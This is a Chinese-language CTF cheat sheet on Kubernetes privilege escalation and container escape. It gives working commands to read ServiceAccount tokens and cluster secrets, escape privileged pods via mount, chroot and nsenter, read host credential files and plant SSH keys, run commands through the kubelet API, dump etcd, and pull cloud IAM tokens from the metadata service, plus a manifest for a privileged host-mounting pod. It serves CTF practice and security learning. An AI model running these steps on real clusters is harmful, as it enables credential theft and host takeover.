---
title: CTF Misc - Kubernetes 安全与容器逃逸
categories:
  - misc
topics:
  - Kubernetes
  - RBAC
  - 容器逃逸
  - ServiceAccount
  - kubelet
  - 云原生
signals:
  - k8s
  - serviceaccount
  - kubectl
  - containerd
  - pod
load_when: 题目在 K8s Pod/容器内，需要提权、横向或逃逸到宿主机。
---

# CTF Misc - Kubernetes 安全与容器逃逸

> **适用版本**: Kubernetes 1.24–1.33、containerd 1.6+、Docker 20+
> **最后更新**: 2026-11-29
> **覆盖**: SA token、RBAC 枚举、特权 Pod 逃逸、hostPath/hostPID、kubelet/etcd、Secrets、云元数据
> **参考**: HackTricks Kubernetes、Kubernetes 官方文档、CDK

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 容器内 `/var/run/secrets/kubernetes.io/serviceaccount/token` 存在。
- 环境变量 `KUBERNETES_SERVICE_HOST`。
- 有 `kubectl`、`crictl`、`docker.sock`。
- 主机名像 `app-7d9f8c-xxxx`。

### 5 分钟检查清单

```bash
env | grep -i kube
ls -la /var/run/secrets/kubernetes.io/serviceaccount/
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
kubectl auth can-i --list 2>/dev/null
mount | grep -E "hostPath|/var/run"
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 有 SA token | 可调 API |
| `pods/exec` 权限 | 进其他 Pod |
| `hostPath` 挂载 | 可能直接读宿主机 |
| `privileged: true` | 直接逃逸 |
| `hostPID` | nsenter |
| `docker.sock` | 控制 Docker |
| 可访问 10250 | kubelet API |

## 核心知识点

### 1. ServiceAccount 与 API

```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
APISERVER=https://kubernetes.default.svc
curl -k -H "Authorization: Bearer $TOKEN" $APISERVER/api/v1/namespaces/default/secrets
```

`kubectl` 需要 `--token` + `--certificate-authority` + `--server`。

### 2. RBAC 枚举

```bash
kubectl auth can-i --list
kubectl get clusterrolebinding -o wide
```

高危权限：

- `pods/exec`、`pods/create`、`secrets/get`、`serviceaccounts/token`。
- `cluster-admin`、`system:masters`。

### 3. 特权容器逃逸

若 `securityContext.privileged=true`：

```bash
# 挂载宿主机根目录
mkdir -p /mnt/host
mount /dev/sda1 /mnt/host   # 或 lsblk 找设备
chroot /mnt/host /bin/sh
```

或用 `nsenter`（hostPID）：

```bash
nsenter -t 1 -m -u -i -n -p -- /bin/sh
```

### 4. hostPath 逃逸

若挂载了 `/`、`/var/lib/docker`、`/var/lib/kubelet`、`/etc`：

- 读宿主机文件（`/etc/shadow`、`/root/.ssh`）。
- 写 `authorized_keys`。
- 通过 kubelet 的 pod 目录写 cron。

### 5. kubelet API

10250 匿名/弱认证时：

```bash
curl -k https://node:10250/pods
curl -k https://node:10250/run/<ns>/<pod>/<container> -d "cmd=id"
```

10255 只读（已废弃）。

### 6. etcd

2379 未授权：

```bash
etcdctl --endpoints=https://node:2379 get / --prefix --keys-only
# 读取 secrets
etcdctl get /registry/secrets/default/flag
```

### 7. Secrets 与镜像

- `kubectl get secret -o yaml`，base64 解码。
- 镜像仓库凭据在 `~/.docker/config.json`。
- 镜像层里可能有 flag（`docker save` 解包）。

### 8. 云元数据

Pod 内访问 `169.254.169.254` 拿节点 IAM 凭据：

```bash
curl -H "Metadata-Flavor: Google" http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token
```

（AWS IMDSv1/v2、Azure、GCP 格式不同。）

## 攻击链与解题流程

### Step 1：确认在 Pod 内

`/.dockerenv`、`/run/.containerenv`、cgroup 内容、主机名。

### Step 2：枚举权限

SA token → `auth can-i`；挂载点；Capabilities（`capsh --print`）。

### Step 3：选逃逸路径

| 条件 | 路径 |
| --- | --- |
| privileged | mount/chroot |
| hostPID | nsenter |
| hostPath / | 直接读写 |
| docker.sock | docker run --privileged |
| kubelet 弱口令 | exec |
| 云元数据 | 云凭据 |

### Step 4：拿 flag

宿主机 `/root/flag`、`/var/lib/kubelet`、K8s Secret、云存储。

## 常见变体与绕过

- **非特权但 Capabilities**：`CAP_SYS_ADMIN` 仍可 mount。
- **只读 rootfs**：写到 emptyDir/hostPath。
- **无 kubectl**：用 curl 调 API。
- **NetworkPolicy**：走 DNS/已允许端口。
- **PodSecurity**：restricted 下找配置错误。
- **Runtime 逃逸**：runc/containerd CVE。

## 工具与脚本模板

### API 调用

```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
curl -sk -H "Authorization: Bearer $TOKEN" \
  https://kubernetes.default.svc/api/v1/namespaces/default/pods
```

### 创建特权 Pod（有 create 权限）

```bash
kubectl apply -f - <<'EOF'
apiVersion: v1
kind: Pod
metadata: {name: pwn}
spec:
  hostPID: true
  containers:
  - name: c
    image: alpine
    securityContext: {privileged: true}
    command: ["/bin/sh","-c","sleep 3600"]
    volumeMounts: [{name: h, mountPath: /host}]
  volumes: [{name: h, hostPath: {path: /}}]
EOF
```

### kubelet exec

```bash
curl -k https://node:10250/run/default/pod/container -d "cmd=cat /flag"
```

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| 用错 API 版本 | 404 | 先 `/api`、`/apis` |
| 证书校验 | TLS 错误 | `-k`/`--insecure-skip-tls-verify` |
| RBAC 只读 | create 失败 | 换 exec/secrets |
| hostPath 只读 | 写失败 | 找可写挂载 |
| 命名空间错 | 404 | 读 SA namespace |
| 云元数据被禁 | 超时 | 检查 NetworkPolicy |

## 进阶方向

- RBAC 组合权限提权。
- Admission Controller 绕过。
- 镜像供应链与签名。
- 容器运行时 CVE 利用。

## 参考来源

- [HackTricks - Kubernetes](https://hacktricks.wiki/en/cloud/kubernetes/index.html) — 访问于 2026-11-29
- [Kubernetes 官方文档](https://kubernetes.io/zh/) — 访问于 2026-11-29
- [CDK 容器逃逸工具](https://github.com/cdk-team/CDK) — 访问于 2026-11-29
- [kubeletctl](https://github.com/cyberark/kubeletctl) — 访问于 2026-11-29
- [Peirates](https://github.com/inguardians/peirates) — 访问于 2026-11-29
